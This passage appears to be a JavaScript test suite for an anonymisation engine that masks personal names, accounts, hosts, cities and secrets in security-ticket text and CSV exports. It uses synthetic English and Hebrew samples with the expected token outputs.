  { name: 'R10b review: a two-column table under a Host row: its labels are never hosts',
    input: 'Host\tws-fin-042\nCity\tSpringfield\nOffice\tRiverside\nThe city office reported it.',
    gone: ['ws-fin-042', 'Springfield', 'Riverside'], keep: ['\nCity\t', '\nOffice\t', 'The city office reported it.'] },
  { name: 'R10b review: a guest nickname with no tenant is one USER token, linked to the guest\'s own address',
    input: 'mailNickname: jane.doe_fabrikam.example#EXT#\nInvited: jane.doe@fabrikam.example', gone: ['jane', 'doe', 'fabrikam'], check: linked('jane.doe_fabrikam.example#EXT#', 'jane.doe@fabrikam.example') },
];

// R11 names and places (1.14.9): larger first-name lists, names in Hebrew letters and in prose, the MDR's name, shared first
// names, cities and sites (GEO), and the R10b leftovers. All values are synthetic.
const sameTok = (a, b) => (out, rows) => { const x = rows.find(r => r.key === a.toLowerCase()), y = rows.find(r => r.key === b.toLowerCase()); return x && y && x.token === y.token ? '' : 'not one token: ' + JSON.stringify([x, y]); };
const nTokens = n => out => { const t = out.match(/NAME_\d+/g) || []; return new Set(t).size === n ? '' : 'expected ' + n + ' NAME tokens, got ' + new Set(t).size; };
const twoNames = out => { const t = out.match(/NAME_\d+/g) || []; return new Set(t).size >= 2 ? '' : 'expected two different NAME tokens'; };
const R11 = [
  // R11.1 First-name lists: a first name of the larger lists counts as a known first name.
  { name: 'R11.1 a weak Name: label with a first name of the larger lists (Polish) is NAME', input: 'Name: Wojciech Nowicki', gone: ['Wojciech', 'Nowicki'], must: [/^Name: NAME_\d+$/] },
  { name: 'R11.1 an email first.last with a first name of the larger lists makes the person; the name in prose gets its token',
    input: 'Sender: zofia.kaminska@fabrikam.example\nZofia Kaminska approved the change.', gone: ['Zofia', 'Kaminska', 'zofia.kaminska'], must: [/^Sender: USER_\d+\nNAME_\d+ approved the change\.$/] },
  { name: 'R11.1 a first name of the larger lists beside an all-caps surname is NAME', input: 'Escalated after a call with Bartosz NOWICKI on Friday.', gone: ['Bartosz', 'NOWICKI'] },
  { name: 'R11.1 Russian, Arabic and Indian first names written in Latin letters, in a weak Name: label',
    input: 'Name: Yevgeny Orlov\nName: Wael Haddad\nName: Kavya Raghunathan', gone: ['Yevgeny', 'Orlov', 'Wael', 'Haddad', 'Kavya', 'Raghunathan'] },
  { name: 'R11.1 a first name that is also an everyday word still needs another piece of evidence: alone in prose it stays',
    input: 'Hope Keller confirmed the reset.\nSummer Sale starts on Monday.\nGrace Period ends today.', exact: true },
  { name: 'R11.1 a first name that is also an everyday word: NAME with a label that vouches for any name; a weak Name: label is no evidence, as before',
    input: 'Full name: Hope Keller\nName: Summer Lindgren', gone: ['Hope', 'Keller'], keep: ['\nName: Summer Lindgren'] },
  { name: 'R11.1 a name in Hebrew letters after a name label is NAME', input: 'שם: איתי לוי\nת"ז: 123456782', gone: ['איתי', 'לוי'], must: [/^שם: NAME_\d+\n/] },
  { name: 'R11.1 a Hebrew first name with a Hebrew surname in a sentence is NAME', input: 'הבדיקה בוצעה על ידי נועה כהן אתמול.', gone: ['נועה כהן'], must: [/^הבדיקה בוצעה על ידי NAME_\d+ אתמול\.$/] },
  { name: 'R11.1 a Hebrew name label with a value that names no person stays', input: 'שם: הקובץ החשוד\nשם הקובץ הוא report.pdf', exact: true },
  { name: 'R11.1 a Hebrew surname alone and a Hebrew first name alone stay readable (they are also words)', input: 'שם: איתי לוי\nהוא ביקש לוי לרכב. אור ירוק.',
    must: [/^שם: NAME_\d+\nהוא ביקש לוי לרכב\. אור ירוק\.$/] },

  // R11.2 Names in prose and in message bodies.
  { name: 'R11.2 a name handed a task in prose is NAME, and "task" is no user', input: 'The end-user task was handed to Pavel Abergil at the helpdesk.',
    gone: ['Pavel', 'Abergil'], must: [/^The end-user task was handed to NAME_\d+ at the helpdesk\.$/] },
  { name: 'R11.2 a name in a message body is NAME', input: 'we checked ws-hr-19 and Ian Rivers confirms the activity was a follow-up of a planned change.',
    gone: ['Ian Rivers'], keep: ['follow-up of a planned change.'] },
  // R11 review: a person found only in prose gets its full name replaced, never a single word (a product's first word would spread:
  // Boston Dynamics, Dell Latitude); a greeting is the evidence that links the first name alone.
  { name: 'R11.2 a person found only in prose: the first name alone stays, unless a greeting names the person',
    input: 'Ksenia Sokolova reported it.\nPlease ask Ksenia to reset the password.\n----\nKsenia Sokolova reported it.\nHi Ksenia,\nPlease ask Ksenia to reset the password.'.split('\n----\n')[1],
    must: [/^(NAME_\d+) reported it\.\nHi \1,\nPlease ask \1 to reset the password\.$/] },
  { name: 'R11.2 a person found only in prose: no single word of it is replaced elsewhere', input: 'Ksenia Sokolova reported it.\nPlease ask Ksenia to reset the password. Sokolova Street is closed.',
    must: [/^NAME_\d+ reported it\.\nPlease ask Ksenia to reset the password\. Sokolova Street is closed\.$/] },
  { name: 'R11.2 product, tool and actor names that start with a first name stay', input: 'Claude Desktop crashed on the host.\nKali Linux was used for the scan.\nTor Browser traffic was seen.\nHazel Sandstorm and Ruby Sleet are actors.\nMark as solved\nWill Smith said nothing.', exact: true },
  { name: 'R11.2 an organization with an everyday word after a first name stays a name only by its label', input: 'The invoice came from Margie Travel and Trey Research.', exact: true },
  { name: 'R11.2 a user after "user" in prose still works; a hyphenated end-user does not make one', input: 'The user jroe7 was locked.\nAn end-user request was opened.',
    gone: ['jroe7'], keep: ['An end-user request was opened.'] },

  // R11.3 The MDR's own name in a mail subject.
  { name: 'R11.3 the MDR in a subject tag is ORG, and the same name later is the same ORG', input: 'Subject: RE: [Quillon MDR] Incident #283725 - Suspicious sign-in for paul.chen\nHello Quillon team,',
    gone: ['Quillon'], must: [/^Subject: RE: \[(ORG_\d+) MDR\] Incident #283725 - Suspicious sign-in for /, /\nHello (ORG_\d+) team,$/], check: (out) => { const t = out.match(/ORG_\d+/g) || []; return new Set(t).size === 1 ? '' : 'two ORG tokens'; } },
  { name: 'R11.3 other subject tags stay', input: 'Subject: [External] RE: [MDR] Incident #283725\nSubject: [EXTERNAL] [SOC] Weekly report', exact: true },

  // R11.4 A shared first name: each full name gets its own token and nothing stays readable.
  { name: 'R11.4 two people with one first name in a To line: two tokens, no surname readable',
    input: 'To: Hiroshi Lindqvist <hiroshil@graphicdesigninstitute.example>; Hiroshi Wiśniewski <hiroshi@graphicdesigninstitute.example>',
    gone: ['Hiroshi', 'Lindqvist', 'Wiśniewski'], mustNot: [/NAME_\d+ Wiśniewski/], check: twoNames },
  { name: 'R11.4 the second person of a To line with addresses is NAME too', input: 'To: Emily Lefebvre <emily.lefebvre@vanarsdel.example>; Shira Watanabe <shiraw@vanarsdel.example>',
    gone: ['Emily', 'Lefebvre', 'Shira', 'Watanabe'], check: twoNames },
  { name: 'R11.4 a known person\'s first name before another surname is another person', input: 'Assigned to: Dana Levi\nDana Katz closed the ticket.',
    gone: ['Dana', 'Levi', 'Katz'], check: twoNames },

  // R11.5 Places: a city list, address lines, place labels, "the <city> office".
  { name: 'R11.5 a postal code and a city in an address is GEO', input: "1, boulevard de l'Exemple\n75006 Paris", gone: ['Paris'], must: [/\n75006 GEO_\d+$/] },
  { name: 'R11.5 a Hebrew address: the city after the street and number is GEO, also a city that is a word',
    input: 'כתובת: רחוב הרצל 92, חיפה\nכתובת: רחוב הנשיא 5, רחובות', gone: ['חיפה', ', רחובות'], must: [/^כתובת: רחוב הרצל 92, GEO_\d+\nכתובת: רחוב הנשיא 5, GEO_\d+$/] },
  { name: 'R11.5 "the <city> office" is GEO', input: 'Hi Dana,\nthe sign-in was me, from the Haifa office.', gone: ['Haifa'], must: [/from the GEO_\d+ office\.$/] },
  { name: 'R11.5 a city of the list in a sentence is GEO', input: 'Ksenia Sokolova from Munich reported that ws-sales-45 was slow after the update.', gone: ['Munich'] },
  { name: 'R11.5 a city that is an everyday word stays without a place context', input: 'Reading the logs now.\nNice work on the report.\nMobile device enrolled.\nSale ends Friday.', exact: true },
  { name: 'R11.5 a city that is an everyday word, with a place context, is GEO', input: 'Office: Reading, UK\nThe Reading office reported it.\n12 King Street, Reading',
    gone: ['Reading'] },
  { name: 'R11.5 a city inside a host name, a domain, a link or an address stays as it is', input: 'ws-munich-01 contacted munich.contoso.example and https://paris.example/login from berlin@fabrikam.example',
    mustNot: [/GEO_\d+/] },
  { name: 'R11.5 a city that is also a first name, in a full name, is the person', input: 'Florence Keller confirmed the change.', must: [/^NAME_\d+ confirmed the change\.$/] },
  { name: 'R11.5 countries and short capitalised codes stay', input: 'The IP is in Singapore, not Israel or Germany.\nOTA update and NIS2 rules.\nThe NIS service was down.', exact: true },
  { name: 'R11.5 a city of the list keeps one token in every letter case', input: 'Sign-in from Munich.\nSIGN-IN FROM MUNICH', must: [/^Sign-in from (GEO_\d+)\.\nSIGN-IN FROM \1$/] },

  // R11.6 From R10b.
  { name: 'R11.6 a labelled city of the list counts in every letter case written with capitals; in lower case only as written',
    input: 'City: Portland\nWe saw PORTLAND and Portland.\nThe portland cement order shipped.', must: [/^City: (GEO_\d+)\nWe saw \1 and \1\.\nThe portland cement order shipped\.$/] },
  { name: 'R11.6 a labelled city that is an everyday word keeps its letter case', input: 'City: Reading\nreading the logs is slow', must: [/^City: GEO_\d+\nreading the logs is slow$/] },
  { name: 'R11.6 a labelled place that is not on the list is replaced elsewhere only in a place context, never in a threat name',
    input: 'Office: Paradise\nParadise Ransomware was seen. The user works in Paradise.', must: [/^Office: (GEO_\d+)\nParadise Ransomware was seen\. The user works in \1\.$/] },
  { name: 'R11.6 an office value with a digit is GEO after a place label; product values still stay', input: 'Office: Building 7\nOffice: Microsoft 365\nOffice: Version 2310',
    must: [/^Office: GEO_\d+\nOffice: Microsoft 365\nOffice: Version 2310$/] },
  { name: 'R11.6 wmic /node: with /user: is a host, not a secret', input: 'wmic /node:ws-fin-07 /user:CONTOSO\\jroe process list',
    must: [/^wmic \/node:HOST_\d+ \/user:DOMAIN_\d+\\USER_\d+ process list$/] },
  { name: 'R11.6 a DeviceToken under 16 characters is a one-way SECRET', input: '{"Platform":"android","DeviceToken":"ws-fin-07x"}\nDeviceToken: fVH6Qw9x-Z2L\n"DeviceToken":"fVH6Qw9xZ2L"',
    gone: ['ws-fin-07x', 'fVH6Qw9x-Z2L', 'fVH6Qw9xZ2L'], mustNot: [/HOST_\d+/], must: [/"DeviceToken":"SECRET_\d+"\}/, /\nDeviceToken: SECRET_\d+\n/] },
  { name: 'R11.6 an empty or placeholder DeviceToken stays', input: '"DeviceToken":"null"\n"DeviceToken":""\nDeviceToken: <redacted>\nDeviceToken: Unknown', exact: true },

  // From the independent review, round 1 (each reproduced on the round's candidate).
  { name: 'R11 review: a surname alone that the larger lists also call a first name is still the person', input: 'From: Dana Levi <dl@corp.example>\nLevi said the rule was not hers.',
    must: [/^From: (NAME_\d+) <USER_\d+>\n\1 said the rule was not hers\.$/] },
  { name: 'R11 review: a particle belongs to the surname (Ben): one person, the first name alone is that person',
    input: 'Reported by Yossi Ben Haim.\nHi Yossi, thanks', must: [/^Reported by (NAME_\d+)\.\nHi \1, thanks$/] },
  { name: 'R11 review: a particle belongs to the surname (Abu): one person, the first name alone is that person',
    input: 'Reported by Ahmed Abu Hassan. Ahmed sent the file.', must: [/^Reported by (NAME_\d+)\. \1 sent the file\.$/] },
  { name: 'R11 review: a city before a capitalised word is no person, and one city keeps one token', input: 'Location: Tel Aviv Branch, 3rd floor\nthe Tel Aviv office',
    mustNot: [/NAME_\d+/], must: [/^Location: (GEO_\d+) Branch, 3rd floor\nthe \1 office$/] },
  { name: 'R11 review: Hebrew everyday words stay (a city that is a word, a phrase of two name words)', input: 'צוות מודיעין האיומים\nגל שני של מתקפות\nדור חדש של נוזקה\nבר מזל\nאור חדש\nאלה שני המשתמשים', exact: true },
  { name: 'R11 review: a capitalised verb or plural after a first name is no surname', input: 'Subject: Ian Clicked the simulated phishing link\nAkira Claims Attack on a hospital\nOcto Tempest Uses SIM Swaps', exact: true },
  { name: 'R11 review: products and brands that start with a first name: never replaced elsewhere',
    input: 'Joe Sandbox score 95\nModel: Dell Latitude 7440\nManufacturer: DELL\nLazarus Hackers and Iran Cyber Army.\nWe attribute it to Iran.\nMicrosoft Viva Engage and Viva Insights\nRSA Archer and RSA 2048. IBM Maximo and IBM QRadar.\nMorgan Stanley and J.P. Morgan.',
    keep: ['Joe Sandbox score 95', 'Manufacturer: DELL', 'Lazarus Hackers and Iran Cyber Army.', 'We attribute it to Iran.', 'Microsoft Viva Engage and Viva Insights', 'RSA Archer and RSA 2048. IBM Maximo and IBM QRadar.', 'J.P. Morgan.'] },
  { name: 'R11 review: a surname that is also a city is the person, not a place', input: 'From: Mark Henderson <mh@corp.example>\nHenderson said yes.',
    must: [/^From: (NAME_\d+) <USER_\d+>\n\1 said yes\.$/] },
  { name: 'R11 review: a city in the query string of a public link stays byte for byte (rule 9)', input: 'https://www.google.com/maps?q=Haifa\ngoogle.com/search?q=Haifa+office+hours', exact: true },
  { name: 'R11 review: a city inside a thing name, a time zone or a German noun stays', input: 'Gaza Cybergang\n(UTC+01:00) Amsterdam, Berlin, Bern, Rome, Stockholm, Vienna\n(UTC+02:00) Jerusalem\nApache Derby, Fuji Xerox, Philips Hue\nDas Essen in der Kantine', exact: true },
  { name: 'R11 review: a CSV row with no header keeps its cells; "Levi,Dana" is two cells', input: 'Dana,Levi,Dana Levi,Haifa,IL',
    must: [/^Dana,Levi,NAME_\d+,GEO_\d+,IL$/] },
  { name: 'R11 review: with an address, the cells of the same person all get the token', input: 'Dana Levi,Dana,Levi,dana.levi@corp.example',
    must: [/^(NAME_\d+),\1,\1,USER_\d+$/] },
  { name: 'R11 review: a Hebrew city with a one-letter prefix, and one written with a hyphen', input: 'גרתי בחיפה ועבדתי בתל אביב\nכתובת: רחוב דיזנגוף 50, תל-אביב',
    must: [/^גרתי ב(GEO_\d+) ועבדתי ב(GEO_\d+)\nכתובת: רחוב דיזנגוף 50, GEO_\d+$/] },
  { name: 'R11 review: the MDR in other subject tag shapes is ORG', input: '[Northwind MDR - SOC] Incident #123456\n[Northwind-MDR] Weekly',
    must: [/^\[(ORG_\d+) MDR - SOC\] Incident #123456\n\[\1-MDR\] Weekly$/] },
  { name: 'R11 review: a lone first name that two people share gets a token of its own, linked to neither',
    input: 'To: Hiroshi Lindqvist <hiroshil@graphicdesigninstitute.example>; Hiroshi Wisniewski <hiroshi@graphicdesigninstitute.example>\nHi Hiroshi,',
    gone: ['Hiroshi'], check: out => { const t = out.match(/NAME_\d+/g) || []; return new Set(t).size === 3 ? '' : 'expected three NAME tokens'; } },

  // From the independent review, round 2 (each reproduced on the round's candidate).
  { name: 'R11 review 2: a surname that is also an everyday word is the person on its own, as in 1.14.8',
    input: 'From: Dana Silver <dana.silver@contoso.example>\nSilver said the server is down.', must: [/^From: (NAME_\d+) <USER_\d+>\n\1 said the server is down\.$/] },
  { name: 'R11 review 2: a first name two people share is hidden everywhere, with a token of its own',
    input: 'From: Dana Levi <dana.levi@contoso.example>\nDana Katz closed the ticket. Later Dana reopened it.', gone: ['Dana', 'Katz', 'Levi'],
    must: [/^From: (NAME_\d+) <USER_\d+>\n(NAME_\d+) closed the ticket\. Later (NAME_\d+) reopened it\.$/], check: nTokens(3), roundTrip: true },
  { name: 'R11 review 2: a surname two people share is hidden everywhere, with a token of its own',
    input: 'From: Dana Levi <dana.levi@contoso.example>\nCc: Moshe Levi <moshe.levi@contoso.example>\nLevi approved the change.', gone: ['Levi'], check: nTokens(3), roundTrip: true },
  { name: 'R11 review 2: a known person written surname first in prose is that person', input: 'From: Dana Levi <dana.levi@contoso.example>\nAs agreed, Levi Dana will send the report.',
    must: [/^From: (NAME_\d+) <USER_\d+>\nAs agreed, \1 will send the report\.$/] },
  { name: 'R11 review 2: a surname of two words written as one (address, prose) is the same person',
    input: 'Reported by: Noa Ben David\nContact: noa.bendavid@contoso.example\nNoa Bendavid confirmed later.', must: [/^Reported by: (NAME_\d+)\nContact: USER_\d+\n\1 confirmed later\.$/], check: nTokens(1) },
  { name: 'R11 review 2: a display name of a column shares its surname: the full name in the next paste is that person',
    pre: ['UserPrincipalName,UserDisplayName\nmoreau@lucerne.example,Solène Moreau\nhelene.moreau@lucerne.example,Hélène Moreau'],
    input: 'Lucerne Publishing invoice for Solène Moreau', gone: ['Solène', 'Moreau'], must: [/ invoice for NAME_\d+$/], roundTrip: true },
  { name: 'R11 review 2: a city that is a person\'s first name in the paste is no place', input: 'Sofia Martinez called the helpdesk. Later Sofia said the VPN failed.',
    mustNot: [/GEO_\d+/], must: [/^NAME_\d+ called the helpdesk\. Later Sofia said the VPN failed\.$/] },
  { name: 'R11 review 2: a city after a title is a surname, never a place', input: 'Mr. Henderson approved the change. Dr Austin will review it.', exact: true },
  { name: 'R11 review 2: a city in a public thing\'s name, or naming a time zone, stays',
    input: 'The user watched Miami Heat highlights and read about the Paris Agreement, the Moscow Exchange and the New York Times.\nLogin at 09:14 Jerusalem time.\nהכניסה בשעה 09:14 לפי אזור זמן ירושלים, לפי שעון ירושלים.', exact: true },
  { name: 'R11 review 2: a capitalised verb after a first name is no surname, also in a Title Case headline',
    input: 'Kevin Escalated the case to tier 2. Kevin Exploits the flaw in the VPN. Lazarus Deploys a new loader.\nCharming Kitten Deploys New Backdoor Against Israeli Targets\nReport: Ivan Encrypts Files On Shared Drives', exact: true },
  { name: 'R11 review 2: a surname of that shape, or before a preposition, is still a person', input: 'James Wells in Haifa confirmed. The case was escalated by Chris Jones to tier 2. Ali Ahmed the analyst replied.',
    gone: ['James Wells', 'Chris Jones', 'Ali Ahmed', 'Haifa'] },
  // Since the gaps of 9 to 23 Nov 2026 the first name after a Hebrew greeting is masked, as after "Hi" (G1.5); the greeting word itself is still no part of a person's name.
  { name: 'R11 review 2: a Hebrew greeting is no person (since 1.15.9 the first name after it is a NAME token, the greeting kept)', input: 'שלום משה,\nהתקבלה התראה על המחשב שלך.', must: [/^שלום NAME_\d+,\nהתקבלה התראה על המחשב שלך\.$/] },
  { name: 'R11 review 2: a city before a site word after a label is GEO', input: 'Site: Tel Aviv Datacenter\nRack: 12', must: [/^Site: GEO_\d+ Datacenter\nRack: 12$/] },
  { name: 'R11 review 2: surnames that are also English words (Waters, Tang) are surnames in prose', input: 'Jason Waters and Mei Tang replied.', gone: ['Jason Waters', 'Mei Tang'] },

  // From the independent review, round 3 (each reproduced on the round's candidate).
  { name: 'R11 review 3: a surname that is also a first name of the lists is the person alone (a first name new on the lists)',
    input: 'From: Itamar Ziv <itamar.ziv@contoso.example>\nZiv clicked the link. Itamar reported it.', must: [/^From: (NAME_\d+) <USER_\d+>\n\1 clicked the link\. \1 reported it\.$/] },
  { name: 'R11 review 3: the same after a requester label', input: 'Requester: Inbal Gilad\nGilad\'s laptop was flagged.', must: [/^Requester: (NAME_\d+)\n\1's laptop was flagged\.$/] },
  { name: 'R11 review 3: a person named like a city of the list, after a person label or with an address, is a person',
    input: 'From: Thai Nguyen <thai.nguyen@contoso.example>\nHi Thai, Nguyen\'s laptop was flagged.\nAssigned to: Beth Shan\nShan will follow up.',
    mustNot: [/GEO_\d+/], must: [/^From: (NAME_\d+) <USER_\d+>\nHi \1, \1's laptop was flagged\.\nAssigned to: (NAME_\d+)\n\2 will follow up\.$/] },
  { name: 'R11 review 3: a person named like a city keeps its surname in the next paste', pre: ['From: Nicolas Romero'],
    input: 'Romero said the VPN works.', gone: ['Romero'], mustNot: [/GEO_\d+/] },
  { name: 'R11 review 3: a first name two people share that is an everyday word or a country stays a word (the greeting too, as before)',
    input: 'Reported by: Mark Evans\nAssigned to: Mark Jones\nHi Mark,\nPlease mark the email as phishing.\nFrom: Israel Cohen <ic@contoso.example>\nTo: Israel Levi <il@contoso.example>\nTraffic from Israel was blocked.',
    keep: ['\nHi Mark,\nPlease mark the email as phishing.\n', '\nTraffic from Israel was blocked.'], gone: ['Evans', 'Jones', 'Cohen', 'Levi'] },
  { name: 'R11 review 3: common surnames ending in -s or -ed are no verbs, in a sentence and in a Title Case title',
    input: 'Laura Roberts the analyst confirmed. Kevin Hughes this morning reported it.\nImpossible Travel Activity For Maria Torres Detected\nIncident Raised By Diane Hastings Regarding Phishing Email',
    gone: ['Laura Roberts', 'Kevin Hughes', 'Maria Torres', 'Diane Hastings'] },
  { name: 'R11 review 3: a known first name before such a surname is a second person', input: 'From: Dana Levi <dana.levi@contoso.example>\nDana Roberts the manager approved.',
    gone: ['Roberts'], check: nTokens(2) },
  { name: 'R11 review 3: brand, firm and holiday names that read as a first name and a surname stay',
    input: 'The lure used Wells Fargo and Morgan Stanley branding. Charles Schwab and Raymond James too. Martin Luther King Day is a holiday. Calvin Klein.', exact: true },
  { name: 'R11 review 3: a city that is a word of a person\'s name is GEO where a place label or a country says place',
    input: 'Paris Hilton themed lure. Login location: Paris, France.\nSofia Martinez called. Login from Sofia, Bulgaria.', must: [/Login location: GEO_\d+, France\.\n/, /Login from GEO_\d+, Bulgaria\.$/] },
  { name: 'R11 review 3: a city before a region code or a region word is GEO; a syndrome or a team is no place',
    input: 'Location: Austin TX\nRegion: Kyiv Oblast\nStockholm syndrome. Manchester United won.', must: [/^Location: GEO_\d+ TX\nRegion: GEO_\d+ Oblast\nStockholm syndrome\. Manchester United won\.$/] },

  // From the independent review, round 4 (each reproduced on the round's candidate).
  { name: 'R11 review 4: a surname that looks like a particle (Le, Ben) is the surname', input: 'From: Huong Le <huong.le@contoso.example>\nHi, Huong Le here.\nRequester: Yossi Ben',
    must: [/^From: (NAME_\d+) <USER_\d+>\nHi, \1 here\.\nRequester: NAME_\d+$/] },
  { name: 'R11 review 4: a person named like a city of the list in a signature, a greeting, a Runner line or other labels is a person',
    input: 'Hi Miguel,\nthe laptop is fine.\nThanks,\nMiguel Hidalgo\n----\nThanks,\nThai Nguyen\nFinance\nRecipients: Thai Nguyen\nAssigned to Thai Nguyen by Noa Levi\nThai Nguyen (Requester) - Nov 2'.split('\n----\n').join('\n'),
    gone: ['Miguel', 'Hidalgo', 'Thai Nguyen'], mustNot: [/GEO_\d+/], must: [/^Hi (NAME_\d+),\nthe laptop is fine\.\nThanks,\n\1\n/] },
  { name: 'R11 review 4: a city before "team" after a label is GEO', input: 'Owner: Tel Aviv team', must: [/^Owner: GEO_\d+ team$/] },
  { name: 'R11 review 4: a surname that is a first name of the engine\'s lists never takes another person in the next paste', pre: ['From: Maya Paul <maya.paul@contoso.example>'],
    input: 'From: Paul <p.weber@contoso.example>\nThanks, Paul', gone: ['Paul'],
    check: (out, rows) => { const mp = rows.find(r => r.key === 'maya paul'); return mp && !out.includes(mp.token) ? '' : 'Paul took the token of Maya Paul: ' + out; } },
  { name: 'R11 review 4: nor someone else in the same paste, nor the second word of a city',
    input: 'Requester: Maya Paul\nPaul from IT said the laptop was reimaged.\nRequester: Maria Jose\nLogin from San Jose.', keep: ['\nPaul from IT said the laptop was reimaged.\n'], must: [/\nLogin from GEO_\d+\.$/] },
  { name: 'R11 review 4: a capitalised past tense after a first name is a verb, also with no article after it',
    input: 'Kevin Escalated it to T2. Kevin Escalated. [Runner] Kevin Reassigned ticket #4411 to SOC T2\nKevin Escalated; Dana Reopened.\nLater kevin escalated it again.', exact: true },
  { name: 'R11 review 4: a brand pair with a possessive stays', input: 'Wells Fargo\'s login page. Charles Schwab\'s site. Calvin Klein\'s ad.', exact: true },
  { name: 'R11 review 4: a city that two people share as a first name is still a place after "from" and a country',
    input: 'Requester: Paris Levi\nCc: Paris Cohen\nLogin from Paris, France at 03:00.', gone: ['Levi', 'Cohen'], must: [/\nLogin from GEO_\d+, France at 03:00\.$/] },
  { name: 'R11 review 4: a city named with its river (Frankfurt am Main) is found by its first word', input: 'Login from Frankfurt. Site: Frankfurt DC',
    must: [/^Login from (GEO_\d+)\. Site: \1 DC$/] },
  // Found while checking that no output masks less than 1.14.8 (the baseline step).
  { name: 'R11 baseline check: a -User switch value is still an account; "end-user" is no label', input: 'Connect-Tool -User svc-roe -Password \'Xq7Rt2Lp9Wz4\'\nThe end-user task was handed over.',
    must: [/^Connect-Tool -User USER_\d+ -Password 'SECRET_\d+'\nThe end-user task was handed over\.$/] },
  { name: 'R11 baseline check: the target of cmdkey /add: and /generic: is a host (1.14.8 masked it as a secret by mistake)',
    input: 'cmdkey /add:srv01 /user:jroe /pass:Autumn2024?\ncmdkey /generic:"srv02" /user:jroe /pass:Autumn2024?', gone: ['srv01', 'srv02'],
    must: [/^cmdkey \/add:HOST_\d+ \/user:USER_\d+ \/pass:SECRET_\d+\ncmdkey \/generic:"HOST_\d+" /] },
];

// R11b (1.14.10): files in and out, item 4: CSV shapes. A semicolon-separated CSV (Excel in many locales), headers read by
// meaning (User, Computer, Owner…), Excel's "sep=" line, and quoted cells that run over several lines. Synthetic only.
const R11B = [
  { name: 'R11b.4 a semicolon CSV: the User and Computer columns are USER and HOST; the header and the actions stay',
    input: 'Timestamp;User;Computer;Action\n2026-11-07 10:00;jroe;ws-fin-07;Logon\n2026-11-07 10:05;dlevi;mkt-laptop;Logoff',
    gone: ['jroe', 'dlevi', 'ws-fin-07', 'mkt-laptop'], keep: ['Timestamp;User;Computer;Action\n', ';Logon\n', ';Logoff'],
    must: [/^Timestamp;User;Computer;Action\n2026-11-07 10:00;USER_\d+;HOST_\d+;Logon\n2026-11-07 10:05;USER_\d+;HOST_\d+;Logoff$/] },
  { name: 'R11b.4 a comma CSV with headers the engine did not know (User, Computer): the accounts are USER',
    input: 'Timestamp,User,Computer,Action\n2026-11-07 10:00,jroe,ws-fin-07,Logon\n2026-11-07 10:05,dlevi,mkt-laptop,Logoff',
    gone: ['jroe', 'dlevi', 'ws-fin-07', 'mkt-laptop'], must: [/^Timestamp,User,Computer,Action\n2026-11-07 10:00,USER_\d+,HOST_\d+,Logon\n2026-11-07 10:05,USER_\d+,HOST_\d+,Logoff$/] },
  { name: 'R11b.4 an Owner column holds names and accounts: a name is NAME, an account USER',
    input: 'Asset,Owner,Status\nLT-0042,Jane Roe,Active\nLT-0043,bcole,Active\nLT-0044,Ahmed abu Hassan,Retired',
    gone: ['Jane', 'Roe', 'bcole', 'Ahmed', 'Hassan'], keep: ['Asset,Owner,Status\n', ',Active\n', ',Retired'],
    check: (out, rows) => { const cat = k => (rows.find(r => r.key === k) || {}).token || ''; return /^NAME_/.test(cat('jane roe')) && /^USER_/.test(cat('bcole')) ? '' : JSON.stringify(rows); } },
  { name: 'R11b.4 a semicolon CSV with quoted cells: UPN, display name and City are masked',
    input: '"UserPrincipalName";"UserDisplayName";"IPAddress";"City"\n"dana.levi@contoso.example";"Dana Levi";"203.0.113.5";"Springfield"\n"omer.k@contoso.example";"Omer Katz";"198.51.100.7";"Riverside"',
    gone: ['dana.levi', 'Dana Levi', 'omer.k', 'Omer Katz', 'Springfield', 'Riverside'], keep: ['"UserPrincipalName";"UserDisplayName";"IPAddress";"City"\n', '"203.0.113.5"'],
    must: [/^"UserPrincipalName";"UserDisplayName";"IPAddress";"City"\n"USER_\d+";"NAME_\d+";"203\.0\.113\.5";"GEO_\d+"\n/] },
  { name: 'R11b.4 Excel\'s "sep=;" line names the delimiter; the header is the next line',
    input: 'sep=;\nTimestamp;AccountName;Result\n2026-11-07 10:00;jroe;success\n2026-11-07 10:05;bcole;failure',
    gone: ['jroe', 'bcole'], keep: ['sep=;\nTimestamp;AccountName;Result\n', ';success\n', ';failure'] },
  { name: 'R11b.4 a quoted cell over several lines (JSON in a Sentinel export) no longer hides the table',
    input: 'TimeGenerated,AdditionalDetails,Account\n2026-11-07T10:00:00Z,"{\n  ""reason"": ""ok"",\n  ""step"": 2\n}",jroe\n2026-11-07T10:05:00Z,"{""reason"": ""ok""}",bcole',
    gone: ['jroe', 'bcole'], keep: ['TimeGenerated,AdditionalDetails,Account\n', '""reason"": ""ok"",\n  ""step"": 2\n}"'] },
  { name: 'R11b.4 a note over several lines is one cell: the account after it is read, the note keeps its words',
    input: 'Id,Note,AccountName\n1,"call back tomorrow,\nthen close",jroe\n2,plain,bcole',
    gone: ['jroe', 'bcole'], keep: ['"call back tomorrow,\nthen close"', ',plain,'] },
  { name: 'R11b.4 a quote that never closes is read line by line, as before',
    input: 'Id,AccountName,Note\n1,jroe,"open quote\n2,bcole,plain\n3,mvered,plain',
    gone: ['jroe', 'bcole', 'mvered'] },
  { name: 'R11b.4 a User column: domain\\user keeps its own shape, an address is one USER, built-in and empty values stay',
    input: 'Time;User;Event\n10:00;CONTOSO\\jroe;4624\n10:01;dana.levi@contoso.example;4624\n10:02;SYSTEM;4672\n10:03;N/A;4672\n10:04;;4672',
    gone: ['jroe', 'dana.levi'], keep: [';SYSTEM;4672\n', ';N/A;4672\n', '10:04;;4672'],
    must: [/\n10:00;DOMAIN_\d+\\USER_\d+;4624\n10:01;USER_\d+;4624\n/] },
  { name: 'R11b.4 a User column with GUIDs, numbers and times: no USER token for them',
    input: 'User,Count,LastSeen\n11111111-2222-4333-8444-555566667777,4,2026-11-07T10:00:00Z\n22222222-3333-4444-8555-666677778888,7,2026-11-07T10:05:00Z',
    mustNot: [/USER_\d/] },
  { name: 'R11b.4 a Device column with operating systems stays; a line with semicolons that is no table stays',
    input: 'Device;OS;Status\nWindows 10;Windows;Compliant\niPhone 14;iOS;Compliant\n\nNote: done; checked; closed', exact: true },
  // From the independent review (round 1).
  { name: 'R11b review: a quote that closes rows later never hides the rows between (every name and account masked, as in 1.14.9)',
    input: 'Display Name,Account Name,Note\nZorvath Quillane,zquill,"started note\nBrimley Ostrander,bostran,plain\nCalyx Venmore,cvenm,plain\nDrusk Hallowey,dhallo,ends"\nEvrin Tolsby,etols,plain',
    gone: ['Zorvath', 'Quillane', 'zquill', 'Brimley', 'Ostrander', 'bostran', 'Calyx', 'Venmore', 'cvenm', 'Drusk', 'Hallowey', 'dhallo', 'Evrin', 'Tolsby', 'etols'] },
